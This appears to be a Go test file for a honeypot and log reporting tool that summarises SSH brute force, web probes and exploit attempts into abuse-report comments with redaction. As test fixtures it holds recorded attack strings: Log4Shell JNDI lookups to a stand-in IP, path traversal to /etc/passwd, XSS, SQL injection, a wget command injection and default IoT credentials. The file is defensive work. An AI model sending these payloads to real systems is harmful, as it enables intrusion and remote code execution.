package reporter

import (
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"github.com/moyaicloud/sneechbot/internal/store"
)

var base = time.Date(2026, 12, 3, 14, 2, 11, 0, time.UTC)

func row(src, kind string, sec int, mod func(*store.EventRow)) store.EventRow {
	r := store.EventRow{Source: src, Kind: kind, Time: base.Add(time.Duration(sec) * time.Second)}
	if mod != nil {
		mod(&r)
	}
	return r
}

func TestBuildCommentCombined(t *testing.T) {
	evs := []store.EventRow{
		row("ssh", "invalid_user", 0, func(r *store.EventRow) { r.Username = "admin" }),
		row("ssh", "invalid_user", 10, func(r *store.EventRow) { r.Username = "ubuntu" }),
		row("ssh", "auth_fail", 20, nil), // valid account: no username stored
		row("ssh", "invalid_user", 252, func(r *store.EventRow) { r.Username = "admin" }),
		row("honeypot", "connect", 30, func(r *store.EventRow) { r.Port = 2323; r.Detail = `root\r\nxc3511\r\n` }),
		row("fail2ban", "ban", 260, func(r *store.EventRow) { r.Detail = "sshd" }),
	}
	got := BuildComment(evs, CommentOptions{
		Suffix:    "Automatically reported by sneechbot.",
		PortLabel: func(p int) string { return "2323/telnet" },
	})
	for _, want := range []string{
		"Activity 2026-12-03 14:02:11 to 14:06:31 UTC (4m 20s): 6 events.",
		"SSH brute-force: 4 failed logins in 4m 12s",
		"2 non-existent usernames tried, most often: admin (x2), ubuntu.",
		`Honeypot: 1 connection to unused port 2323/telnet; sent on 2323/telnet: "root\r\nxc3511\r\n".`,
		"Banned by fail2ban (jail: sshd).",
		"Automatically reported by sneechbot.",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("comment missing %q:\n%s", want, got)
		}
	}
}

func TestBuildCommentLoginAttemptFirst(t *testing.T) {
	labels := map[int]string{2222: "2222/ssh", 2323: "2323/telnet", 5555: "5555/adb"}
	evs := []store.EventRow{
		row("honeypot", "probe", 0, func(r *store.EventRow) { r.Port = 2222; r.Detail = `SSH-2.0-Go\r\n` }),
		row("honeypot", "probe", 5, func(r *store.EventRow) { r.Port = 5555; r.Detail = `CNXN\x00` }),
		row("honeypot", "probe", 9, func(r *store.EventRow) { r.Port = 2323; r.Detail = `\xff\xfd\x01` }),
		row("honeypot", "login_attempt", 12, func(r *store.EventRow) { r.Port = 2323; r.Detail = `root\r\nxc3511\r\n` }),
	}
	got := BuildComment(evs, CommentOptions{PortLabel: func(p int) string { return labels[p] }})
	want := `Activity 2026-12-03 14:02:11 to 14:02:23 UTC (12s): 4 events. ` +
		`Honeypot: 4 connections to 3 unused ports: 2222/ssh, 2323/telnet (x2), 5555/adb, ` +
		`including 1 login attempt at a fake login prompt; login attempt on 2323/telnet: "root\r\nxc3511\r\n"; ` +
		`sent on 2222/ssh: "SSH-2.0-Go\r\n".`
	if got != want {
		t.Fatalf("comment:\n got %s\nwant %s", got, want)
	}
}

func TestRedactor(t *testing.T) {
	red := NewRedactor([]string{"example.com", " my-shop.example.com ", "ab"})
	for in, want := range map[string]string{
		"at My-Shop.Example.com, about": "at [redacted], about",
		"administrator@my-shop.exam…":   "administrator@[redacted]…",
		"/old/EXAMPLE.CO…":              "/old/[redacted]…",
		"/old/ex…":                      "/old/ex…", // could be anything
		"my-shop.exam":                  "my-shop.exam",
		"my-shop.exam… and more":        "my-shop.exam… and more",
		"exa…":                          "[redacted]…",
		"…":                             "…",
		"":                              "",
	} {
		if got := red(in); got != want {
			t.Errorf("%q became %q, want %q", in, got, want)
		}
	}
}

// A report shows no part of a redact term, wherever its text was cut and
// whatever an attacker hides in the middle.
func TestBuildCommentRedactsPartsOfTerms(t *testing.T) {
	path := func(p string) func(*store.EventRow) {
		return func(r *store.EventRow) { r.Detail = "GET " + p + ` HTTP/1.1\nUser-Agent: x` }
	}
	for want, r := range map[string]store.EventRow{
		"/backup/2026/december/daily/[redacted]": row("web", "probe", 0, path("/backup/2026/december/daily/my-shop.example.com/.env")),
		"/old/[redacted]/.env":                   row("web", "probe", 0, path("/old/my%00-shop.example%0a.com/.env")),
		// Usernames are stored cut to 32 characters.
		"administrator@[redacted]…": row("ssh", "invalid_user", 0, func(r *store.EventRow) { r.Username = "administrator@my-shop.example.co…" }),
	} {
		got := BuildComment([]store.EventRow{r}, CommentOptions{Redact: []string{"my-shop.example.com"}})
		if !strings.Contains(got, want) || strings.Contains(got, "shop") {
			t.Errorf("want %q in: %s", want, got)
		}
	}
}

func TestBuildCommentRedactsAndLimits(t *testing.T) {
	var evs []store.EventRow
	for i := 0; i < 200; i++ {
		u := "user" + strings.Repeat("x", i%7) + string(rune('a'+i%26)) + "-MyHost.Example.com"
		evs = append(evs, row("ssh", "invalid_user", i, func(r *store.EventRow) { r.Username = u }))
	}
	evs = append(evs, row("honeypot", "connect", 1, func(r *store.EventRow) {
		r.Port = 23
		r.Detail = strings.Repeat("é", 300) // multi-byte, to test rune-safe truncation
	}))
	got := BuildComment(evs, CommentOptions{Redact: []string{"myhost.example.com"}, MaxLen: 300})
	if strings.Contains(strings.ToLower(got), "myhost") {
		t.Fatalf("hostname not redacted: %s", got)
	}
	if !strings.Contains(got, "[redacted]") {
		t.Fatalf("expected redaction: %s", got)
	}
	if len(got) > 300 || !utf8.ValidString(got) {
		t.Fatalf("len=%d valid=%v", len(got), utf8.ValidString(got))
	}
	full := BuildComment(evs, CommentOptions{Redact: []string{"myhost.example.com"}})
	if !strings.Contains(full, "(+") || len(full) > 1024 || strings.Contains(strings.ToLower(full), "myhost") {
		t.Fatalf("default length: missing overflow note or over 1024 bytes (%d): %s", len(full), full)
	}
}

func TestBuildCommentScansOnly(t *testing.T) {
	evs := []store.EventRow{
		row("ssh", "scan", 0, func(r *store.EventRow) { r.Detail = "no SSH identification string" }),
		row("ssh", "scan", 0, func(r *store.EventRow) { r.Detail = "no SSH identification string" }),
	}
	got := BuildComment(evs, CommentOptions{})
	want := "2 events at 2026-12-03 14:02:11 UTC. SSH scanning: 2 connections without a valid handshake (no SSH identification string)."
	if got != want {
		t.Fatalf("got  %q\nwant %q", got, want)
	}
}

// A day-long brute force: the comment carries the span, activity per hour,
// rates and the most-tried usernames, and fits in AbuseIPDB's limit.
func TestBuildCommentLongCampaignStatistics(t *testing.T) {
	e := NewEvidence(CommentOptions{Suffix: "Automatically reported by sneechbot."})
	names := []string{"admin", "root", "ubuntu", "test", "oracle", "git", "postgres", "user", "ftp", "pi", "guest"}
	n := 0
	start := base.Truncate(time.Hour) // 14:00 UTC
	// Hours 0-18, skipping 4, 9 and 14: active in 16 of 19; hour 5 is the busiest.
	for h := 0; h < 19; h++ {
		if h%5 == 4 {
			continue
		}
		per := 100
		if h == 5 {
			per = 900
		}
		for i := 0; i < per; i++ {
			at := time.Duration(h)*time.Hour + time.Duration(i)*time.Hour/time.Duration(per)
			u := names[n%len(names)]
			if n%3 == 0 {
				u = "admin" // the most tried
			}
			e.Add(store.EventRow{Source: "ssh", Kind: "invalid_user", Username: u, Time: start.Add(at)})
			n++
		}
	}
	for i := 0; i < 3; i++ {
		e.Add(store.EventRow{Source: "fail2ban", Kind: "ban", Detail: []string{"sshd", "sshd", "recidive"}[i],
			Time: start.Add(time.Duration(i+1) * 6 * time.Hour)})
	}
	got := e.Comment()
	for _, want := range []string{
		"Activity 2026-12-03 14:00 to 2026-12-04 08:59 UTC (18h 59m): 2,403 events, active in 16 of 19 hours, peak 900 in one hour.",
		"SSH brute-force: 2,400 failed logins over 18h 59m (about 126 an hour)",
		"11 non-existent usernames tried, most often: admin (x9",
		"(+3 more)",
		"Banned by fail2ban 3 times (jails: sshd, recidive).",
		"Automatically reported by sneechbot.",
	} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in:\n%s", want, got)
		}
	}
	if len(got) > 1024 {
		t.Errorf("comment is %d bytes", len(got))
	}
	if e.Count() != 2403 || !e.First().Equal(start) {
		t.Errorf("count=%d first=%v", e.Count(), e.First())
	}
}

func TestCommentKeepsSuffixWhenCut(t *testing.T) {
	var evs []store.EventRow
	for i := 0; i < 50; i++ {
		evs = append(evs, row("honeypot", "probe", i, func(r *store.EventRow) {
			r.Port = 1000 + i
			r.Detail = strings.Repeat("A", 200)
		}))
	}
	got := BuildComment(evs, CommentOptions{Suffix: "Automatically reported by sneechbot.", MaxLen: 200,
		PortLabel: func(p int) string { return strings.Repeat("p", 30) }})
	if len(got) > 200 || !strings.HasSuffix(got, "… Automatically reported by sneechbot.") {
		t.Fatalf("%d bytes: %s", len(got), got)
	}
}

func TestRate(t *testing.T) {
	at := time.Date(2026, 12, 28, 6, 0, 0, 0, time.UTC)
	for _, c := range []struct {
		n    int
		d    time.Duration
		want string
	}{
		{1, 0, ""},
		{6, 90 * time.Second, " in 1m 30s"},
		{5, 12*time.Hour + 5*time.Minute, " over 12h 5m"}, // slower than one every two hours
		{8, 12*time.Hour + 5*time.Minute, " over 12h 5m (about 1 an hour)"},
		{2400, 19*time.Hour + 5*time.Minute, " over 19h 5m (about 126 an hour)"},
	} {
		if got := rate(c.n, at, at.Add(c.d)); got != c.want {
			t.Errorf("%d in %v: %q, want %q", c.n, c.d, got, c.want)
		}
	}
}

func TestCommasAndDuration(t *testing.T) {
	for n, want := range map[int]string{0: "0", 999: "999", 1000: "1,000", 1234567: "1,234,567", -1000: "-1,000"} {
		if got := Commas(n); got != want {
			t.Errorf("Commas(%d) = %s", n, got)
		}
	}
	for d, want := range map[time.Duration]string{45 * time.Second: "45s", 252 * time.Second: "4m 12s",
		19*time.Hour + 39*time.Minute: "19h 39m", 51 * time.Hour: "2d 3h"} {
		if got := duration(d); got != want {
			t.Errorf("duration(%s) = %s", d, got)
		}
	}
}

func TestTruncateRuneSafe(t *testing.T) {
	s := strings.Repeat("ü", 20) // 40 bytes
	got := truncate(s, 11)
	if !utf8.ValidString(got) || len(got) > 11 {
		t.Fatalf("%q (%d bytes)", got, len(got))
	}
}

// Blocked connections never go into a report, not even next to other
// evidence: not as text, not in the event count, not in the time span.
func TestCommentLeavesOutFirewall(t *testing.T) {
	blocked := func(sec, port int) store.EventRow {
		return row("ufw", "blocked", sec, func(r *store.EventRow) { r.Port = port; r.Detail = "TCP" })
	}
	ssh := []store.EventRow{row("ssh", "auth_fail", 0, nil), row("ssh", "auth_fail", 60, nil)}
	with := append([]store.EventRow{blocked(-7200, 3389), blocked(30, 445)}, ssh...)
	with = append(with, blocked(7200, 23))
	if got, want := BuildComment(with, CommentOptions{}), BuildComment(ssh, CommentOptions{}); got != want {
		t.Fatalf("firewall events changed the comment:\n got %s\nwant %s", got, want)
	}
	e := NewEvidence(CommentOptions{})
	e.Add(blocked(0, 22))
	if e.Count() != 0 || e.Comment() != "" {
		t.Fatalf("firewall only: count %d, comment %q", e.Count(), e.Comment())
	}
}

func TestBuildCommentHTTPDecoy(t *testing.T) {
	labels := map[int]string{8088: "8088/http", 2222: "2222/ssh"}
	evs := []store.EventRow{
		row("honeypot", "probe", 0, func(r *store.EventRow) { r.Port = 8088; r.Detail = `GET / HTTP/1.1` }),
		row("honeypot", "exploit", 3, func(r *store.EventRow) {
			r.Port = 8088
			r.Detail = `GET /?x=${jndi:ldap://198.51.100.1/a} HTTP/1.1\nUser-Agent: Mozilla/5.0`
		}),
		row("honeypot", "exploit", 6, func(r *store.EventRow) {
			r.Port = 8088
			r.Detail = `GET /?y=${jndi:dns://198.51.100.1/b} HTTP/1.1`
		}),
		row("honeypot", "exploit", 9, func(r *store.EventRow) { r.Port = 8088; r.Detail = `GET /boaform/admin/formLogin HTTP/1.1` }),
		row("honeypot", "probe", 12, func(r *store.EventRow) { r.Port = 2222; r.Detail = `SSH-2.0-Go\r\n` }),
	}
	got := BuildComment(evs, CommentOptions{PortLabel: func(p int) string { return labels[p] }})
	for _, want := range []string{
		"exploit attempts: Log4Shell (x2), router/IoT exploit",
		`exploit attempt on 8088/http: "GET /?x=${jndi:ldap://198.51.100.1/a} HTTP/1.1\nUser-Agent: Mozilla/5.0"`,
		`sent on 2222/ssh: "SSH-2.0-Go\r\n"`,
	} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in:\n%s", want, got)
		}
	}
}

func TestBuildCommentWeb(t *testing.T) {
	req := func(sec int, kind, detail string) store.EventRow {
		return row("web", kind, sec, func(r *store.EventRow) { r.Detail = detail })
	}
	evs := []store.EventRow{
		req(0, "probe", `GET /.env HTTP/1.1\nUser-Agent: Mozilla/5.0`),
		req(1, "probe", `GET /.env HTTP/1.1`),
		req(2, "probe", `GET /.git/config HTTP/1.1`),
		req(3, "probe", `GET /wp-login.php HTTP/1.1`),
		req(4, "exploit", `GET /?x=${jndi:ldap://198.51.100.1/a} HTTP/1.1\nUser-Agent: Mozilla/5.0`),
		req(5, "exploit", `GET /cgi-bin/.%2e/.%2e/etc/passwd HTTP/1.1`),
	}
	got := BuildComment(evs, CommentOptions{})
	want := `Web: 6 malicious requests; probes for 3 sensitive paths: /.env (x2), /.git/config, /wp-login.php; ` +
		`exploit attempts: Log4Shell, path traversal, system file read; e.g. "GET /?x=${jndi:ldap://198.51.100.1/a} HTTP/1.1".`
	if !strings.Contains(got, want) {
		t.Fatalf("comment:\n got %s\nwant …%s", got, want)
	}
}

// Requests that only look like an attack are named as such, and harmless ones
// that an older version stored are left out.
func TestBuildCommentSuspiciousWeb(t *testing.T) {
	e := NewEvidence(CommentOptions{})
	add := func(sec int, kind, detail string) {
		e.Add(row("web", kind, sec, func(r *store.EventRow) { r.Detail = detail }))
	}
	add(0, "exploit", `GET /search?q=union+select+example HTTP/1.1`)
	add(1, "probe", `GET /wp-admin/admin-ajax.php HTTP/1.1`)
	if e.Count() != 0 || e.WebEnough(1) {
		t.Fatalf("counted %d harmless requests", e.Count())
	}
	add(2, "suspicious", `GET /?a=\"><script>alert(1)</script> HTTP/1.1\nUser-Agent: Mozilla/5.0`)
	add(3, "suspicious", `GET /?a=\"><script>alert(1)</script> HTTP/1.1\nUser-Agent: Mozilla/5.0`)
	add(4, "suspicious", `GET /search?q=1'+or+1=1 HTTP/1.1`)
	if e.WebEnough(3) || !e.WebEnough(2) {
		t.Errorf("different requests: %v", e.webKeys)
	}
	add(5, "probe", `GET /.env HTTP/1.1`)
	if !e.WebEnough(3) {
		t.Errorf("different requests: %v", e.webKeys)
	}
	want := `Web: 4 malicious requests; probes for 1 sensitive path: /.env; attack patterns: XSS (x2), SQL injection; ` +
		`e.g. "GET /?a=\"><script>alert(1)</script> HTTP/1.1".`
	if got := e.Comment(); !strings.Contains(got, want) {
		t.Errorf("comment:\n got %s\nwant …%s", got, want)
	}
	add(6, "exploit", `GET /?x=1;wget+http://a.example/x HTTP/1.1`)
	want = `exploit attempts: command injection; attack patterns: XSS (x2), SQL injection; e.g. "GET /?x=1;wget+http://a.example/x HTTP/1.1".`
	if got := e.Comment(); !strings.Contains(got, want) || !e.WebEnough(100) {
		t.Errorf("comment:\n got %s\nwant …%s", got, want)
	}
}

func TestBuildCommentMail(t *testing.T) {
	var evs []store.EventRow
	for i := 0; i < 30; i++ {
		evs = append(evs, row("mail", "auth_fail", i*240, func(r *store.EventRow) { r.Detail = "smtp" }))
	}
	for i := 0; i < 7; i++ {
		evs = append(evs, row("mail", "auth_fail", i*60, func(r *store.EventRow) { r.Detail = "imap" }))
	}
	got := BuildComment(evs, CommentOptions{})
	if !strings.Contains(got, "Mail login brute-force: 37 failed logins over 1h 56m (about 19 an hour); SMTP 30, IMAP 7.") {
		t.Fatalf("comment = %s", got)
	}
}
